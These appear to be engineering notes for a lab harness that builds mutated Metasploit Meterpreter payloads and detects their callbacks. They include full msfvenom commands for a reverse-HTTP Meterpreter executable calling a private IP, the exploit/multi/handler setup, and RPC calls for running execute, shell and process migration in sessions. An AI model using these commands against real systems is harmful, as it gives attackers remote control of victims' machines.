# Metasploit integration notes

Tested against metasploit-framework `6.5.16-dev-6b9b599a52` with Ruby 3.4.13
(rbenv, pinned by the repo's `.ruby-version`).

## Payload generation

MutaGen-ICE runs the candidate worktree's own `msfvenom` directly:

```text
<ruby> <worktree>/msfvenom -p windows/x64/meterpreter_reverse_http \
  LHOST=192.168.88.13 LPORT=8888 -f exe -o <worktree>/tmp/msf_http_8888.exe
```

with `BUNDLE_GEMFILE=<worktree>/Gemfile` and the pinned Ruby's `bin/` prepended
to `PATH`. `msfvenom` adds the worktree's `lib/` to `$LOAD_PATH`, so candidate
edits to modules such as `lib/msf/core/payload/windows/x64/reverse_http_x64.rb`
or the loader/payload modules change the generated executable. No C toolchain
is involved for the shared framework payload; the native Meterpreter binaries
come from the `metasploit-payloads` gem, with overrides searched first in
`~/.msf4/payloads/meterpreter/` and the framework's `data/meterpreter/`.

The config uses the stageless payload `windows/x64/meterpreter_reverse_http`
(~276 KB PE, ~270 KB payload). It embeds the Meterpreter stage, reflective
loader, and transport configuration directly in the generated executable, so
candidate worktree changes to the stage/loader generation and candidate-local
`data/meterpreter` overrides are baked into the exe and no stage download is
needed from the handler. The running handler must use the matching stageless
payload name, `windows/x64/meterpreter_reverse_http`.

For comparison, the staged payload `windows/x64/meterpreter/reverse_http`
(used by `config_staged.json`) generates only the HTTP stager (~7.7 KB PE,
~700-900 bytes payload); it phones home to the handler, which serves the
Meterpreter stage DLL from the handler framework's `metasploit-payloads`
binaries. That config uses its own `metasploit_staged` project/work tree and
requires the handler to use the staged payload name
`windows/x64/meterpreter/reverse_http`.

## Callback detection: msgrpc MessagePack RPC

The running `msfconsole` with `exploit/multi/handler` hosts the sessions. Load
the in-console RPC plugin so the callback plugin can query the same framework
instance:

```text
load msgrpc User=msf Pass=mutagen ServerHost=127.0.0.1 ServerPort=55552
```

`plugin/msgrpc.rb` starts the framework's `Msf::RPC::Service` HTTP server
(default `http://127.0.0.1:55552/api/`) with `binary/message-pack` POST bodies.
Each request is a MessagePack array:

```text
["auth.login", "<user>", "<pass>"]
  -> {"result" => "success", "token" => "TEMP..."}

["session.list", "<token>"]
  -> { 1 => {"type" => "meterpreter", "tunnel_local" => "...",
             "tunnel_peer" => "...", "via_exploit" => "...",
             "via_payload" => "...", "desc" => "Meterpreter",
             "info" => "USER @ HOST", "workspace" => "",
             "session_host" => "...", "session_port" => 53381,
             "target_host" => "", "username" => "...",
             "uuid" => "1izkzg0k", "exploit_uuid" => "...",
             "routes" => "", "arch" => "x64", "platform" => "windows"} }
```

Errors are returned as a MessagePack map with `"error" => true`,
`"error_message"`/`"error_string"`, `"error_code"`, and `"error_backtrace"`.
Tokens expire after a few minutes of inactivity; the plugin logs in lazily and
re-authenticates once if `session.list` reports an invalid token.

`sid_pool` in `lib/msf/core/session_manager.rb` increments monotonically and
never reuses IDs within a framework process, so the plugin uses the session ID
as the unique callback `id` for snapshot/wait detection. The payload UUID is
reported separately as `uuid`.

`msgrpc` uses plain HTTP and no SSL by default (unlike standalone `msfrpcd`,
which defaults to HTTPS on port 55553). The config explicitly sets
`ssl: false`, `port: 55552`.

## Scenario command RPC

Meterpreter scenario commands use the session RPC methods in
`lib/msf/core/rpc/v10/rpc_session.rb`:

```text
["session.meterpreter_run_single", "<token>", 1, "execute -f tasklist.exe"]
  -> {"result" => "success"}

["session.interactive_read", "<token>", 1]
  -> {"data" => "Process 4321 created.\r\n"}

["session.interactive_write", "<token>", 1, "tasklist.exe & echo __MUTAGEN_DONE_...__"]
  -> {"result" => "success"}
```

`session.meterpreter_run_single` runs the command asynchronously in the
session console and appends output to the session's `Rex::Ui::Text::Output::Buffer`;
`session.interactive_read` drains that buffer. The plugin polls until the
command-specific completion marker appears (`Process <pid> created.` for
`execute`, `Migration completed successfully.` for `migrate`, or a unique
completion-marker line for `shell`) and treats `[-]` console lines as errors.

For `shell`, the plugin first runs the Meterpreter `shell` command, waits for
`Channel <id> created.`, then writes the scenario command through
`session.interactive_write` (which forwards to the interacting channel) and
finishes by writing `exit` to close the shell channel. For `migrate`, a
process name is resolved with `ps -S <name> -x`, parsed from Meterpreter's
process table and converted to a PID before running `migrate <pid>`;
`migrate` keeps the same session ID after the operation completes.

## Server setup (proven test configuration)

In `~/repos/metasploit-framework`:

```text
./msfvenom -p windows/x64/meterpreter_reverse_http \
  LHOST=192.168.88.13 LPORT=8888 -f exe -o tmp/msf_http_8888.exe

./msfconsole -q
use exploit/multi/handler
set PAYLOAD windows/x64/meterpreter_reverse_http
set LHOST 0.0.0.0
set LPORT 8888
set ExitOnSession false
run -j
load msgrpc User=msf Pass=mutagen ServerHost=127.0.0.1 ServerPort=55552
```

The handler listens on `0.0.0.0:8888`; the callback RPC listener is
`127.0.0.1:55552`. Without a database connected Metasploit warns about payload
UUID tracking, but sessions still open and appear in `session.list`.

## MessagePack dependency

The plugin uses the `msgpack` Python library (see `requirements.txt`) to encode
and decode `msgrpc` RPC bodies instead of maintaining a hand-written codec.
Requests are packed with `use_bin_type=True`; responses are unpacked with
`raw=False` and `strict_map_key=False` so both integer session IDs and Ruby's
bin-encoded strings are accepted, then normalized to text for the callback API.
